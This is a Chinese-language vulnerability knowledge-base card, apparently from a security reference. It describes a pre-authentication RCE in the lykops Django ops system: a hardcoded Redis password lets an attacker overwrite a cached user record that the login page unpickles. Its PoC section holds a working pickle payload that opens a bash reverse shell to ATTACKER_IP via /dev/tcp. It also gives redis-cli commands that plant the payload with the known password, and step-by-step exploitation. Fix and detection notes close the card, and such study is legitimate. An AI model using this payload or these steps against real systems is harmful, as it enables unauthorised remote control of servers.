---
id: web-python-deserialization-redis-userinfo-cache-pickle-login-rce
title: lykops 运维系统 Redis 用户信息缓存 pickle.loads：源码硬编码/默认 Redis 口令（1qaz2wsx）可写 lykops:userinfo 键，访问登录页即触发前台 RCE
type: scenario
domain: web
path: web/python/deserialization
technique: redis-userinfo-cache-pickle-loads-login-rce
tags:
- python
- django
- redis
- pickle
- deserialization
- cache
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V941
  verified_at: '2026-11-18T02:02:57+08:00'
  notes: 已对照原文与关键图（04/08/10/11/13/14）核对：login() 在方法判断/鉴权前先 get_userinfo(username=adminuser)（图 08 第 80-81 行）、Op_Redis.get fmt='obj' 直接 pickle.loads（图 11）、redis 中 lykops:userinfo 存 pickle 用户记录（图 13）、set 恶意 pickle 后访问登录页触发反弹 shell（图 14）均一致；文章明确 Redis 为硬编码密码 1qaz2wsx，标题已由「默认口令」改为「源码硬编码/默认 Redis 口令（1qaz2wsx）」。dedup_review 成立：与 Django FileBasedCache .djcache 卡（写缓存文件触发 cache_page）写入面/触发点不同，与 django-redis-session-gopher 卡（SSRF+gopher 改 Session）环境与链不同，属同模式不同场景（append_scenario）。未验证点：图 13 的 redis-cli 会话未显示 -a 认证过程，口令信息以原文文本为准；文章标题写「Redis 未授权」但正文利用的是硬编码口令，卡中已按正文表述。
url: /docs/web/python/deserialization/web-python-deserialization-redis-userinfo-cache-pickle-login-rce/
draft: false
kb_aliases:
- lykops Redis pickle RCE
- lykops:userinfo 缓存键
- Op_Redis fmt=obj pickle.loads
- Django Redis 用户缓存反序列化
- Redis 缓存值 pickle 反序列化
---

## 一句话结论

lykops 运维系统（Django 1.11）把用户信息以 pickle 序列化后缓存在 Redis 的 `lykops:userinfo` 键中，登录页在鉴权前调用 `get_userinfo` 并按 `fmt='obj'` 执行 `pickle.loads`；当 Redis 使用源码中硬编码/默认口令暴露时，攻击者可直接覆写该键为 `__reduce__` 恶意对象，访问 `/login.html` 即在前台未授权触发命令执行。

## 原理

- 数据流：路由 `^login.html` → `Login.login` 先调用 `usermanager_api.get_userinfo(username=adminuser)`（默认超管名 `lykops`），`get_userinfo` 再调用 `redisclient.get(userinfo_rediskey, fmt='obj')`；Redis 取不到才回落 MongoDB。
- 反序列化点：`Op_Redis.get(name, fmt='str')` 中先 `result = self.connector.get(name)` 取字节；`fmt == 'str'` 时 `bytes2string`，`fmt == 'obj'` 时直接 `pickle.loads(result)`。即 Redis 里存的是“Python 对象”，读取即反序列化。
- 攻击成立原因：pickle 反序列化会执行 payload 中的 `__reduce__` 返回值（如 `(os.system, ('命令',))`），而该键可被外部写入——Redis 口令是源码/默认配置中的固定值（原文环境 `1qaz2wsx`），且 Redis 对攻击者可达。
- 触发时机：登录函数在判断请求方法、校验用户之前就先取用户信息，因此访问登录页即可触发，无需任何凭据（前台 RCE）。
- 副作用：Django 登录流程会反复读取该键，恶意值会让进程反复反序列化并阻塞，表现为网站卡死；恢复需要把键重置（原文重置为 `1`）。

## 触发条件

- 目标部署 lykops（代码仓库默认配置，Django 1.11），Redis 使用默认/硬编码口令或未授权可访问，且对攻击者可写。
- Python 3 环境（payload 引用 `posix.system` 即可，无需目标定义类）。
- 应用对缓存值直接 `pickle.loads`，未做类型白名单或改用 JSON。

## 利用步骤

1. 生成 pickle payload：自定义类 `__reduce__` 返回 `(os.system, ('bash -i >& /dev/tcp/<attacker>/<port> 0>&1',))`，`pickle.dumps` 得到二进制串。
2. 以默认/硬编码口令连接 Redis（或利用未授权访问），把 `lykops:userinfo` 设置为该二进制串（`redis-cli -x set` 可写原始字节）。
3. 访问 `/login.html` 或提交登录表单，服务器取用户信息时 `pickle.loads` 执行 payload，获得 Web 进程权限的反弹 shell。
4. 利用完成后把 `lykops:userinfo` 重置为普通值（如 `1`），恢复网站。

## PoC

```python
import pickle, os
class P:
    def __reduce__(self):
        return (os.system, ("bash -i >& /dev/tcp/ATTACKER_IP/1337 0>&1",))
open("payload.bin", "wb").write(pickle.dumps(P()))
```

```bash
# 默认口令连接并写入恶意缓存值（二进制安全）
redis-cli -h TARGET -a 1qaz2wsx -x set lykops:userinfo < payload.bin
# 触发：浏览器访问 http://TARGET/login.html
# 恢复
redis-cli -h TARGET -a 1qaz2wsx set lykops:userinfo 1
```

## 变体与关联

- 与 [[web-python-deserialization-django-redis-session-gopher-pickle-rce]] 同属“Redis 中存 pickle 值”模式，但那条链是 Django 缓存 Session 后端、经 SSRF/gopher 写入；本卡是应用自建的用户信息缓存键，写入面是 Redis 弱口令/未授权，触发点是登录页。
- 通用根因：应用把 Redis 当对象存储并对不可信缓存值 `pickle.loads`；同类面还包括 Celery 结果、Django 缓存后端、自建 `fmt='obj'` 封装。
- Redis 暴露面变体：未授权访问、默认口令、源码硬编码口令（本案例为硬编码 `1qaz2wsx`）。

## 检测与防御

- 修复：缓存值改用 JSON 等安全格式，禁止对 Redis 值 `pickle.loads`；Redis 设置强口令并仅监听内网，配置 bind/防火墙与 ACL。
- 加固：不要在源码/默认配置中硬编码 Redis 口令；Web 进程最小权限。
- 检测：Redis 中出现以 `\x80\x03` 等 pickle 协议头开头的异常值；`lykops:userinfo` 等缓存键被非应用进程写入；Web 进程加载 pickle 中出现 `posix.system`/`os.system`/`subprocess` 全局引用；登录页请求后 Web 进程异常外连或卡死。
